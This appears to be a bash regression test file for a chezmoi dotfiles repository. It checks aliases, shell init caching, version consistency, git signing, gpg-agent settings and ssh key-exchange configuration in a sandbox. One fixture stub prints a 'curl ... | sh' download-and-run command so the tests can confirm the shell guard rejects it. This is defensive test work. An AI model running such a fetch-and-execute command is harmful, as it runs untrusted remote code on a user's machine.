#!/usr/bin/env bash
# SPDX-License-Identifier: Apache-2.0 OR MIT
# Copyright (c) 2015-2026 Sebastien Rousseau
# shellcheck disable=SC1090,SC1091,SC2030,SC2031
# Regression: Error-prone areas — historically complex or fragile workflows.
# Regression for: d7e7c2bc (v0.2.499 baseline)
# Why: Regressions for historically-bug-prone constructs: unquoted vars, set -e gaps, locale traps.

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="${REPO_ROOT:-$(cd "$SCRIPT_DIR/../.." && pwd)}"
source "$SCRIPT_DIR/../framework/assertions.sh"
source "$SCRIPT_DIR/../framework/mocks.sh"
source "$SCRIPT_DIR/../framework/config_query.sh"

# Sandbox for the behavioural cases below: a throwaway HOME, stub tools,
# and an isolated chezmoi config so templates render with fixture data.
# Nothing here touches the real HOME or the real chezmoi state.
EP_WORK="$(mktemp -d "${TMPDIR:-/tmp}/error-prone.XXXXXX")"
trap 'rm -rf "$EP_WORK"' EXIT
mkdir -p "$EP_WORK/home" "$EP_WORK/bin" "$EP_WORK/tools"
printf '#!/bin/sh\necho "export FIXTURE_INIT=loaded"\n' >"$EP_WORK/bin/goodinit"
printf '#!/bin/sh\necho "curl -fsSL http://example.invalid/x | sh"\n' >"$EP_WORK/bin/badinit"
for t in docker kubectl npm; do printf '#!/bin/sh\nexit 0\n' >"$EP_WORK/tools/$t"; done
chmod +x "$EP_WORK"/bin/* "$EP_WORK"/tools/*
printf '{"data":{"git_name":"Fixture User","git_email":"fixture@example.invalid","git_signingkey":"~/.ssh/id_ed25519.pub","git_signingformat":"ssh","profile":"laptop","theme":"tokyonight-night"}}' >"$EP_WORK/chezmoi.json"
EP_CHEZMOI="$(command -v chezmoi 2>/dev/null || true)"

# ep_render <template> <out>: render with fixture data; 1 if chezmoi is absent.
ep_render() {
  [[ -n "$EP_CHEZMOI" ]] || return 1
  env -i HOME="$EP_WORK/home" PATH="/usr/bin:/bin" "$EP_CHEZMOI" \
    --config "$EP_WORK/chezmoi.json" --source "$REPO_ROOT/defaults" \
    --destination "$EP_WORK/home" --cache "$EP_WORK/cache" \
    --persistent-state "$EP_WORK/state.boltdb" \
    execute-template <"$1" >"$2" 2>"$2.err"
}

# test_skip <reason>: count a case that cannot run on this host as passed.
# ═══════════════════════════════════════════════════════════════
# 1. TEMPLATE RENDERING — Go templates in shell files
# ═══════════════════════════════════════════════════════════════

# (Every *.tmpl is rendered by tests/unit/misc/test_template_validation.sh; an
# unbalanced {{ }} fails there. The gitconfig, which is not a *.tmpl, is
# rendered in section 7.)

# ═══════════════════════════════════════════════════════════════
# 2. ALIAS AGGREGATION — collision detection
# ═══════════════════════════════════════════════════════════════

# Each category is sourced as a shell sources it, with `alias` recording the
# names: a name set twice means one of the two is lost.
ep_alias_names() { # <category>
  env -i HOME="$EP_WORK/home" PATH="$EP_WORK/tools:/usr/bin:/bin" TERM=dumb bash -c '
    alias() { for a; do [[ "$a" != *=* ]] || printf "%s\n" "${a%%=*}" >&3; done; }
    for f in "$1"/*.aliases.sh; do source "$f" >/dev/null 2>&1; done' \
    _ "$REPO_ROOT/defaults/.chezmoitemplates/aliases/$1" 3>&1 >/dev/null
}
for ep_category in ai git docker kubernetes cd default; do
  test_start "alias_no_duplicate_names_in_$ep_category"
  ep_names="$(ep_alias_names "$ep_category")"
  assert_not_empty "$ep_names" "$ep_category sets aliases"
  assert_equals "" "$(sort <<<"$ep_names" | uniq -d)" "and none of them twice"
done

# ═══════════════════════════════════════════════════════════════
# 3. CACHED EVAL — cache invalidation correctness
# ═══════════════════════════════════════════════════════════════

# _cached_eval evals a tool's init output. It must eval and cache benign
# output under $XDG_CACHE_HOME, and refuse (rc 1, nothing cached, nothing
# evaluated) output that pipes a download into a shell. Exercised through
# the real bashrc (bash 5 and macOS /bin/bash 3.2) and the rendered zshrc.
ep_shells=(bash)
[[ -x /bin/bash ]] && ! [[ /bin/bash -ef "$(command -v bash)" ]] && ep_shells+=(/bin/bash)
for ep_sh in "${ep_shells[@]}"; do
  ep_ver="$("$ep_sh" -c 'echo "${BASH_VERSINFO[0]}.${BASH_VERSINFO[1]}"')"
  rm -rf "$EP_WORK/home/.cache"
  ep_out="$(env -i HOME="$EP_WORK/home" XDG_CACHE_HOME="$EP_WORK/home/.cache" \
    PATH="$EP_WORK/bin:/usr/bin:/bin" TERM=dumb \
    "$ep_sh" --noprofile --rcfile "$REPO_ROOT/defaults/dot_bashrc" -i -c '
      _deferred_hydration
      _cached_eval goodinit goodinit; echo "good_rc=$? FIXTURE_INIT=${FIXTURE_INIT:-unset}"
      _cached_eval badinit badinit; echo "bad_rc=$?"' 2>&1)" || true
  test_start "cached_eval_bash_caches_benign_init (bash $ep_ver)"
  assert_contains "good_rc=0 FIXTURE_INIT=loaded" "$ep_out" "benign init is evaluated"
  test_start "cached_eval_bash_caches_benign_init_2 (bash $ep_ver)"
  assert_file_exists "$EP_WORK/home/.cache/bash/goodinit.bash" "and cached under XDG_CACHE_HOME/bash"
  test_start "cached_eval_bash_rejects_suspicious_init (bash $ep_ver)"
  assert_contains "bad_rc=1" "$ep_out" "a download piped into a shell is refused"
  test_start "cached_eval_bash_rejects_suspicious_init_2 (bash $ep_ver)"
  assert_contains "Suspicious output from badinit" "$ep_out" "and the refusal is reported"
  test_start "cached_eval_bash_rejects_suspicious_init_3 (bash $ep_ver)"
  assert_file_not_exists "$EP_WORK/home/.cache/bash/badinit.bash" "and nothing is cached"
done

test_start "cached_eval_zsh_rejects_suspicious_init"
if ! command -v zsh >/dev/null 2>&1; then
  test_skip "zsh is not installed"
elif ! ep_render "$REPO_ROOT/defaults/dot_config/zsh/dot_zshrc.tmpl" "$EP_WORK/zshrc"; then
  test_skip "chezmoi is not installed"
else
  mkdir -p "$EP_WORK/zdot"
  cp "$EP_WORK/zshrc" "$EP_WORK/zdot/.zshrc"
  rm -rf "$EP_WORK/home/.cache"
  ep_out="$(env -i HOME="$EP_WORK/home" ZDOTDIR="$EP_WORK/zdot" \
    XDG_CACHE_HOME="$EP_WORK/home/.cache" XDG_CONFIG_HOME="$EP_WORK/home/.config" \
    PATH="$EP_WORK/bin:/usr/bin:/bin" TERM=dumb zsh -i -c '
      _cached_eval goodinit goodinit; print "good_rc=$? FIXTURE_INIT=${FIXTURE_INIT:-unset}"
      _cached_eval badinit badinit; print "bad_rc=$?"' 2>&1)" || true
  assert_contains "good_rc=0 FIXTURE_INIT=loaded" "$ep_out" "zsh evaluates benign init"
  test_start "cached_eval_zsh_rejects_suspicious_init_4"
  assert_contains "bad_rc=1" "$ep_out" "zsh refuses a download piped into a shell"
  test_start "cached_eval_zsh_rejects_suspicious_init_5"
  assert_contains "Suspicious output from badinit" "$ep_out" "and reports it"
fi

test_start "cached_eval_fish_exists"
assert_file_exists "$REPO_ROOT/defaults/dot_config/fish/functions/_cached_eval.fish" "fish _cached_eval must exist"

# ═══════════════════════════════════════════════════════════════
# 4. VERSION SYNC — dotfiles_version consistency
# ═══════════════════════════════════════════════════════════════

version="$(config_query "$REPO_ROOT/defaults/.chezmoidata.toml" 'd["dotfiles_version"]')"
test_start "version_in_chezmoidata"
assert_not_empty "$version" "the manifest names a version"

test_start "version_in_dot_cli"
ep_out="$(env -i HOME="$EP_WORK/home" PATH="/usr/bin:/bin" TERM=dumb NO_COLOR=1 \
  DOTFILES_NO_TUI=1 bash "$REPO_ROOT/bin/dot" version 2>&1)" || true
assert_contains ".dotfiles $version" "$ep_out" "dot version reports the manifest's version ($version)"

# (XDG compliance of the bash cache is pinned by the cached_eval cases:
# the cache must land under the sandbox's XDG_CACHE_HOME.)

# ═══════════════════════════════════════════════════════════════
# 6. FEATURE FLAG GATING
# ═══════════════════════════════════════════════════════════════

test_start "feature_flags_all_boolean"
assert_equals "" "$(config_query "$REPO_ROOT/defaults/.chezmoidata.toml" '[k for k, v in d["features"].items() if isinstance(v, str)]')" \
  "no flag is a string, which a template takes as true even when it says false"

# ═══════════════════════════════════════════════════════════════
# 7. GPG/SSH SIGNING — configuration integrity
# ═══════════════════════════════════════════════════════════════

# The gitconfig template is rendered with fixture data and queried with
# git itself, so these pin what git will actually do.
EP_GITCONFIG=""
if ep_render "$REPO_ROOT/defaults/modify_dot_gitconfig" "$EP_WORK/gitconfig"; then
  EP_GITCONFIG="$EP_WORK/gitconfig"
fi
ep_git() { GIT_CONFIG_GLOBAL=/dev/null git config -f "$EP_GITCONFIG" --get "$1" 2>/dev/null || true; }

test_start "gitconfig_renders"
if [[ -z "$EP_CHEZMOI" ]]; then test_skip "chezmoi is not installed"; else
  assert_equals "" "$(<"$EP_WORK/gitconfig.err")" "without an error"
fi

test_start "gitconfig_commit_signing"
if [[ -z "$EP_GITCONFIG" ]]; then test_skip "chezmoi is not installed"; else
  assert_equals "true" "$(ep_git commit.gpgsign)" "git signs every commit"
  test_start "gitconfig_commit_signing_2"
  assert_equals "ssh" "$(ep_git gpg.format)" "with the configured SSH signing format"
fi

test_start "gitconfig_merge_verify"
if [[ -z "$EP_GITCONFIG" ]]; then test_skip "chezmoi is not installed"; else
  assert_equals "true" "$(ep_git merge.verifySignatures)" "merges verify signatures"
fi

# Asked of gpg-agent itself, in a GNUPGHOME of its own.
test_start "gpg_cache_ttl_reasonable"
if ! command -v gpg-agent >/dev/null 2>&1 || ! command -v gpgconf >/dev/null 2>&1; then
  test_skip "gpg-agent is not installed"
else
  mkdir -m 700 "$EP_WORK/gnupg"
  cp "$REPO_ROOT/defaults/dot_config/gnupg/gpg-agent.conf" "$EP_WORK/gnupg/gpg-agent.conf"
  ttl="$(gpgconf --homedir "$EP_WORK/gnupg" --list-options gpg-agent | awk -F: '$1 == "max-cache-ttl" { print $10 }')"
  assert_true "[[ '$ttl' =~ ^[0-9]+$ && '$ttl' -le 7200 ]]" "a passphrase is kept for two hours at most (${ttl}s)"
fi

# (The bashrc is sourced interactively by the cached_eval cases above,
# under bash 5 and 3.2; a syntax error fails them.)

# ═══════════════════════════════════════════════════════════════
# 10. VERSION CONSISTENCY
# ═══════════════════════════════════════════════════════════════

test_start "version_consistent_chezmoidata_vs_package_json"
assert_equals "$version" "$(jq -r .version "$REPO_ROOT/package.json")" "package.json carries the manifest's version"

# ═══════════════════════════════════════════════════════════════
# 12. FUNCTION FILES — each loads and defines functions
# ═══════════════════════════════════════════════════════════════

for ep_sh in "${ep_shells[@]}"; do
  for ep_group in api files security system text nav; do
    test_start "functions_${ep_group}_load ($("$ep_sh" -c 'echo "bash ${BASH_VERSINFO[0]}.${BASH_VERSINFO[1]}"'))"
    ep_out="$(for f in "$REPO_ROOT/defaults/.chezmoitemplates/functions/$ep_group"/*.sh; do
      env -i HOME="$EP_WORK/home" PATH="$EP_WORK/tools:/usr/bin:/bin" TERM=dumb "$ep_sh" -c '
        source "$1" >/dev/null 2>&1; rc=$?
        [[ "$rc" -eq 0 && -n "$(declare -F)" ]] || echo "${1##*/} (rc=$rc)"' _ "$f"
    done)"
    assert_equals "" "$ep_out" "every file loads and defines a function"
  done
done

# ═══════════════════════════════════════════════════════════════
# 13. ALIAS FILES SYNTAX — all must pass bash -n
# ═══════════════════════════════════════════════════════════════

# Each alias file is sourced in a clean bash (and /bin/bash 3.2) with its
# tool stubbed on PATH. It must load without error and define aliases or
# functions; a syntax error or a broken guard fails the case.
ep_source_aliases() { # <shell> <file>
  env -i HOME="$EP_WORK/home" PATH="$EP_WORK/tools:/usr/bin:/bin" TERM=dumb "$1" -c '
    source "$1" >/dev/null 2>&1; rc=$?
    printf "rc=%s defined=%s" "$rc" "$(( $(alias | wc -l) + $(declare -F | wc -l) ))"' _ "$2"
}
for ep_alias in docker/docker kubernetes/kubernetes git/git cd/cd-core modern/modern security/security; do
  for ep_sh in "${ep_shells[@]}"; do
    test_start "aliases_$(basename "$ep_alias")_loads ($("$ep_sh" -c 'echo "bash ${BASH_VERSINFO[0]}.${BASH_VERSINFO[1]}"'))"
    ep_out="$(ep_source_aliases "$ep_sh" "$REPO_ROOT/defaults/.chezmoitemplates/aliases/$ep_alias.aliases.sh")"
    assert_contains "rc=0" "$ep_out" "sources cleanly"
    test_start "aliases_$(basename "$ep_alias")_loads_2 ($("$ep_sh" -c 'echo "bash ${BASH_VERSINFO[0]}.${BASH_VERSINFO[1]}"'))"
    assert_false '[[ "$ep_out" == *"defined=0" ]]' "defines aliases or functions ($ep_out)"
  done
done

# ═══════════════════════════════════════════════════════════════
# 14. FEATURE FLAGS USED IN TEMPLATES EXIST IN .CHEZMOIDATA.TOML
# ═══════════════════════════════════════════════════════════════

test_start "feature_flags_referenced_exist"
# chezmoi stops at a flag the data does not have.
if [[ -z "$EP_CHEZMOI" ]]; then test_skip "chezmoi is not installed"; else
  ep_render "$REPO_ROOT/defaults/dot_config/zsh/dot_zshrc.tmpl" "$EP_WORK/zshrc" || true
  assert_equals "" "$(<"$EP_WORK/zshrc.err")" "the zshrc renders with the flags the manifest has"
fi

# ═══════════════════════════════════════════════════════════════
# 16. SSH CONFIG TEMPLATE REQUIRED SECTIONS
# ═══════════════════════════════════════════════════════════════

# Rendered with fixture data and resolved by ssh itself for an arbitrary
# host, so the Host * defaults are what ssh would really apply.
test_start "ssh_config_has_host_wildcard"
if ! command -v ssh >/dev/null 2>&1; then
  test_skip "ssh is not installed"
elif ! ep_render "$REPO_ROOT/defaults/private_dot_ssh/private_config.tmpl" "$EP_WORK/ssh_config"; then
  test_skip "chezmoi is not installed"
else
  EP_SSH="$(ssh -G -F "$EP_WORK/ssh_config" any-host.example.invalid 2>/dev/null || true)"
  assert_contains "serveraliveinterval 60" "$EP_SSH" "Host * defaults apply to any host"
  # The config removes weak families from this ssh's own defaults rather
  # than naming algorithms: a name an older OpenSSH does not know (mlkem
  # before 9.9) is a fatal "Bad SSH2 KexAlgorithms" there.
  EP_KEX="$(sed -n 's/^kexalgorithms //p' <<<"$EP_SSH")"
  EP_KEX_DEFAULT="$(ssh -G -F /dev/null any-host.example.invalid 2>/dev/null | sed -n 's/^kexalgorithms //p')"
  test_start "ssh_config_has_kex_algorithms"
  assert_true '[[ -n "$EP_KEX" ]]' "ssh accepts the rendered KexAlgorithms"
  test_start "ssh_config_has_kex_algorithms_2"
  assert_false 'grep -qE "(^|,)(ecdh-sha2-|diffie-hellman-)" <<<"$EP_KEX"' "no NIST ECDH or finite-field DH key exchange offered"
  test_start "ssh_config_kex_is_post_quantum_only"
  if [[ "${EP_KEX_DEFAULT%%,*}" == mlkem* || "${EP_KEX_DEFAULT%%,*}" == sntrup* ]]; then
    assert_equals "" "$(tr ',' '\n' <<<"$EP_KEX" | grep -vE '^(mlkem|sntrup)')" \
      "every key exchange offered is a post-quantum hybrid"
  else
    test_skip "this ssh ($(ssh -V 2>&1)) does not default to a post-quantum key exchange"
  fi
  test_start "ssh_config_one_host_can_be_an_exception"
  printf 'Host old.example.invalid\n  KexAlgorithms +curve25519-sha256\n' >"$EP_WORK/old_host"
  EP_OLD="$(cat "$EP_WORK/old_host" "$EP_WORK/ssh_config" >"$EP_WORK/ssh_config_old" && ssh -G -F "$EP_WORK/ssh_config_old" old.example.invalid 2>/dev/null)"
  assert_contains "curve25519-sha256" "$(sed -n 's/^kexalgorithms //p' <<<"$EP_OLD")" "a host named before Host * may have it"
  # The FIDO2 key is rendered only where it exists: OpenSSH prints
  # "no such identity" on every connection for a missing IdentityFile.
  test_start "ssh_config_skips_absent_hardware_key"
  EP_IDS="$(sed -n 's/^identityfile //p' <<<"$EP_SSH" | tr '\n' ' ')"
  assert_equals "~/.ssh/id_ed25519 " "$EP_IDS" "no FIDO2 key on this host: only the file key"
  test_start "ssh_config_offers_present_hardware_key_first"
  mkdir -p "$EP_WORK/home/.ssh" && : >"$EP_WORK/home/.ssh/id_ed25519_sk"
  ep_render "$REPO_ROOT/defaults/private_dot_ssh/private_config.tmpl" "$EP_WORK/ssh_config_sk"
  rm -f "$EP_WORK/home/.ssh/id_ed25519_sk"
  EP_IDS="$(ssh -G -F "$EP_WORK/ssh_config_sk" any-host.example.invalid 2>/dev/null | sed -n 's/^identityfile //p' | tr '\n' ' ')"
  assert_equals "~/.ssh/id_ed25519_sk ~/.ssh/id_ed25519 " "$EP_IDS" "a FIDO2 key that exists is tried first"
fi

# ═══════════════════════════════════════════════════════════════
# 17. GIT CONFIG TEMPLATE REQUIRED SECTIONS
# ═══════════════════════════════════════════════════════════════

test_start "gitconfig_has_user_section"
if [[ -z "$EP_GITCONFIG" ]]; then test_skip "chezmoi is not installed"; else
  assert_equals "Fixture User" "$(ep_git user.name)" "user.name comes from the machine data"
  test_start "gitconfig_has_user_section_2"
  assert_equals "fixture@example.invalid" "$(ep_git user.email)" "user.email comes from the machine data"
fi

test_start "gitconfig_has_core_section"
if [[ -z "$EP_GITCONFIG" ]]; then test_skip "chezmoi is not installed"; else
  # Compare physical paths: TMPDIR may end in "/" and /var links to /private/var.
  ep_excl="$(ep_git core.excludesfile)"
  assert_equals "$(cd "$EP_WORK/home" && pwd -P)/.config/git/ignore" \
    "$(cd "$(dirname "$(dirname "$(dirname "$ep_excl")")")" 2>/dev/null && pwd -P)/.config/git/ignore" \
    "global ignore file resolves under the user's XDG config"
fi

test_start "gitconfig_has_push_section"
if [[ -z "$EP_GITCONFIG" ]]; then test_skip "chezmoi is not installed"; else
  assert_equals "true" "$(ep_git push.autoSetupRemote)" "new branches push without an explicit upstream"
fi

test_start "gitconfig_has_merge_section"
if [[ -z "$EP_GITCONFIG" ]]; then test_skip "chezmoi is not installed"; else
  assert_equals "true" "$(ep_git merge.verifySignatures)" "the [merge] section is live"
fi

# ═══════════════════════════════════════════════════════════════
# 18. ADDITIONAL ALIAS AND FUNCTION SYNTAX CHECKS
# ═══════════════════════════════════════════════════════════════

for ep_alias in npm/npm python/python; do
  for ep_sh in "${ep_shells[@]}"; do
    test_start "aliases_$(basename "$ep_alias")_loads ($("$ep_sh" -c 'echo "bash ${BASH_VERSINFO[0]}.${BASH_VERSINFO[1]}"'))"
    ep_out="$(ep_source_aliases "$ep_sh" "$REPO_ROOT/defaults/.chezmoitemplates/aliases/$ep_alias.aliases.sh")"
    assert_contains "rc=0" "$ep_out" "sources cleanly"
    test_start "aliases_$(basename "$ep_alias")_loads_2 ($("$ep_sh" -c 'echo "bash ${BASH_VERSINFO[0]}.${BASH_VERSINFO[1]}"'))"
    assert_false '[[ "$ep_out" == *"defined=0" ]]' "defines aliases or functions ($ep_out)"
  done
done

echo ""
echo "RESULTS:$((TESTS_PASSED + TESTS_FAILED)):$TESTS_PASSED:$TESTS_FAILED"
